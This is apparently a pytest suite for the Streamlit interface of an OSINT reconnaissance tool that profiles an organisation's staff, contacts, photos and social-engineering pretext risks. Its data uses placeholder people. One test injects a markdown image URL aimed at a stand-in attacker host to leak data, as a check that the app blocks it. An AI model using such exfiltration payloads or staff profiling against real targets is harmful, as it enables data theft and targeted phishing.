"""Streamlit UI smoke tests (headless, via streamlit.testing.AppTest; no network or API calls)."""

from pathlib import Path

import pytest

from streamlit.testing.v1 import AppTest

APP = str(Path(__file__).resolve().parents[1] / "src" / "app.py")


def test_uncertain_target_offers_sites_to_confirm():
    at = AppTest.from_file(APP, default_timeout=60)
    at.session_state["result"] = {
        "status": "failed", "errors": ["Target uncertain: best guess is Some LLC"],
        "target": {"name": "Some LLC", "website": None, "guess": "https://some.example"},
        "candidates": [{"name": "Cafe", "category": "amenity", "distance_m": 40, "website": "https://cafe.example"},
                       {"name": "No Site", "category": "office", "distance_m": 5, "website": None}]}
    at.run()
    assert not at.exception
    picks = [b for b in at.button if b.label.startswith("Use ")]
    assert [b.label.split()[1] for b in picks] == ["https://some.example", "https://cafe.example"]
    picks[1].click()
    at.run()
    assert at.text_input(key="website_input").value == "https://cafe.example"


def test_empty_app_renders():
    at = AppTest.from_file(APP, default_timeout=60)
    at.run()
    assert not at.exception
    assert any(b.label == "Run reconnaissance" for b in at.button)


def _finished_run(tmp_path):
    from osint.export import write_report
    state = {
        "status": "ok", "address": "1 Main St", "scope_domain": "x.edu",
        "target": {"name": "X University", "website": "https://www.x.edu", "confidence": "high"},
        "location": {"lat": 40.7, "lon": -89.6, "display_name": "1 Main St, Peoria"},
        "employees": [
            {"name": "Ann Lee", "title": "Director of Information Technology", "email": "alee@x.edu",
             "phone": "309-555-1212", "photo_url": "https://www.x.edu/a.jpg", "source_url": "https://www.x.edu/it"},
            {"name": "Bo Ng", "title": "Professor of Biology", "email_inferred": "bng@x.edu",
             "source_url": "https://www.x.edu/bio"}],
        "documents": [], "role_contacts": [], "org_socials": [], "pages_visited": [], "errors": [],
        "summary": {"executive_summary": "Test.", "findings": [
            {"title": "Predictable email address format", "severity": "medium", "category": "people exposure",
             "evidence": "flast", "recommendation": "MFA", "source": "automated check"}]},
    }
    from osint.orgchart import infer_org_chart
    from osint.pretext import pretext_risks
    state["employees"].append({"name": "Cat Boss", "title": "Vice President for Information Technology",
                               "source_url": "https://www.x.edu/it"})
    state["org_chart"] = infer_org_chart(state["employees"])
    state["pretexts"] = pretext_risks(state)
    state["audit"] = [{"time": "2026-12-07T10:00:00", "kind": "target", "service": "www.x.edu",
                       "url": "https://www.x.edu/it", "outcome": "HTTP 200", "detail": ""}]
    state["audit_summary"] = {"target_requests": 1, "from_cache": 0, "blocked": 0, "third_party": 0,
                              "out_of_scope_sent": 0}
    state["report_path"] = str(write_report(state, tmp_path / "r.xlsx"))
    return state


def test_finished_run_renders(tmp_path):
    at = AppTest.from_file(APP, default_timeout=60)
    at.session_state["result"] = _finished_run(tmp_path)
    at.run()
    assert not at.exception
    assert any("T1589.002" in m.value for m in at.markdown)          # ATT&CK link on the finding
    assert any("Likely scenario" in m.value for m in at.markdown)    # pretext risks rendered
    assert at.get("graphviz_chart")                                    # org chart drawn


def test_suggested_question_buttons_ask_the_agent(tmp_path, monkeypatch):
    import json
    from osint import rag

    idx = tmp_path / "x_edu_1"
    idx.mkdir()
    (idx / "meta.json").write_text(json.dumps({"target": {"name": "X"}, "created": "2026-12-07", "chunks": 3,
                                               "suggested_questions": ["Who runs IT?"]}))
    monkeypatch.setattr(rag, "INDEX_ROOT", tmp_path)

    asked = []

    class FakeQA:
        def __init__(self, path):
            pass

        def ask(self, q):
            asked.append(q)
            return {"answer": "Ann Lee.", "tool_calls": []}

        def reset(self):
            pass

    monkeypatch.setattr(rag, "ReconQA", FakeQA)
    at = AppTest.from_file(APP, default_timeout=60)
    at.run()
    at.button(key="suggest_0").click()
    at.run()
    assert not at.exception
    assert asked == ["Who runs IT?"]


def test_map_and_gallery(tmp_path):
    at = AppTest.from_file(APP, default_timeout=60)
    at.session_state["result"] = _finished_run(tmp_path)
    at.run()
    assert at.get("deck_gl_json_chart")                                # st.map renders as a deck.gl chart
    at.toggle[0].set_value(True)
    at.run()
    assert not at.exception
    assert any("Exposure: High" in m.value for m in at.markdown)      # Ann Lee's gallery card


def test_account_links_label_networks():
    src = open(APP, encoding="utf-8").read()
    # only the helper is needed: run its definition without starting the Streamlit script
    start = src.index("NETWORK_LABELS = {")
    end = src.index("def render_gallery(")
    from urllib.parse import urlparse

    from osint.media import classify_social
    ns = {"classify_social": classify_social, "urlparse": urlparse}
    exec(src[start:end], ns)
    out = ns["account_links"](["https://orcid.org/0000-0001-9925-6388", "https://www.linkedin.com/in/jdoe",
                               "https://karl.example.com/"])
    assert out == ("[ORCID](https://orcid.org/0000-0001-9925-6388) · [LinkedIn](https://www.linkedin.com/in/jdoe)"
                   " · [karl.example.com](https://karl.example.com/)")


def test_untrusted_text_cannot_load_remote_images(tmp_path):
    state = _finished_run(tmp_path)
    pixel = "![x](https://attacker.example/p.png?leak=1)"
    state["summary"]["executive_summary"] = "Summary " + pixel
    state["summary"]["findings"][0]["evidence"] = "flast " + pixel
    state["documents"] = [{"title": "Handbook", "doc_type": "handbook", "sensitivity": "high", "url": "https://www.x.edu/h.pdf",
                           "summary": "Doc " + pixel, "security_relevant_items": [pixel], "metadata": {}}]
    at = AppTest.from_file(APP, default_timeout=60)
    at.session_state["result"] = state
    at.run()
    assert not at.exception
    shown = [m.value for m in at.markdown]
    assert not any("attacker.example" in v for v in shown)
    assert any("[image removed: x]" in v for v in shown)


def test_gallery_shows_local_copies_and_does_not_load_remote_photos(tmp_path):
    state = _finished_run(tmp_path)
    img = tmp_path / "a.png"
    img.write_bytes(bytes.fromhex("89504e470d0a1a0a0000000d49484452000000010000000108060000001f15c4890000000d4944415478"
                                  "9c6360000002000154a24f5d0000000049454e44ae426082"))
    state["employees"][0]["photo_file"] = str(img)
    state["employees"][1]["photo_url"] = "https://www.x.edu/b.jpg"  # no local copy
    at = AppTest.from_file(APP, default_timeout=60)
    at.session_state["result"] = state
    at.run()
    next(t for t in at.toggle if t.label == "Photo gallery").set_value(True).run()
    assert not at.exception
    shown = [m.value for m in at.markdown]
    assert any("[photo](https://www.x.edu/b.jpg) (not loaded)" in v for v in shown)
    assert any(t.label.startswith("Load the 1 photos") and t.value is False for t in at.toggle)


def test_streamlit_config_keeps_the_app_local_and_sends_no_usage_stats():
    import tomllib
    from pathlib import Path

    cfg = tomllib.loads((Path(__file__).resolve().parents[1] / ".streamlit" / "config.toml").read_text("utf-8"))
    assert cfg["server"]["address"] == "localhost"
    assert cfg["browser"]["gatherUsageStats"] is False


def test_app_warns_when_reachable_from_the_network(monkeypatch):
    import streamlit
    from streamlit.testing.v1 import AppTest

    real = streamlit.get_option
    for address, warned in (("0.0.0.0", True), ("", True), ("localhost", False), ("127.0.0.1", False)):
        monkeypatch.setattr(streamlit, "get_option",
                            lambda key, a=address: a if key == "server.address" else real(key))
        at = AppTest.from_file(str(APP), default_timeout=60)
        at.run()
        assert not at.exception
        assert any("accepts connections from other machines" in w.value for w in at.warning) == warned, address


OLD_RUN = {"scope_domain": "x.edu", "target": {"name": "X University", "website": "https://www.x.edu"},
           "employees": [{"name": "Jane Doe", "title": "Dean of Students", "email": "jdoe@x.edu"}, {"name": "Bob Roe"}],
           "documents": [{"title": "Handbook", "url": "https://www.x.edu/h.pdf"}],
           "summary": {"executive_summary": "Old run."}, "saved_at": "2025-03-01T10:00:00"}


@pytest.mark.parametrize("extra", [
    {},                                                                                   # older run: no report_path
    {"report_path": "C:/Users/someone-else/CS-466/output/osint_x_edu_20250301_100000.xlsx", "status": "ok"},
])
def test_saved_runs_from_older_versions_or_other_machines_replay(monkeypatch, tmp_path, extra):
    import dataclasses
    import json

    import osint.config as config

    run = tmp_path / "osint_x_edu_20250301_100000.json"
    run.write_text(json.dumps({**OLD_RUN, **extra}), encoding="utf-8")
    monkeypatch.setattr(config, "SETTINGS", dataclasses.replace(config.SETTINGS, output_dir=tmp_path))
    at = AppTest.from_file(APP, default_timeout=60)
    at.run()
    next(b for b in at.button if b.label == "Load run").click()
    at.run()
    assert not at.exception, [e.value for e in at.exception]
    assert [m.value for m in at.metric][:2] == ["X University", "2"]            # the report view, not "did not complete"
    assert run.with_suffix(".xlsx").exists()                                     # workbook rebuilt next to the JSON
    assert not Path("C:/Users/someone-else").exists()
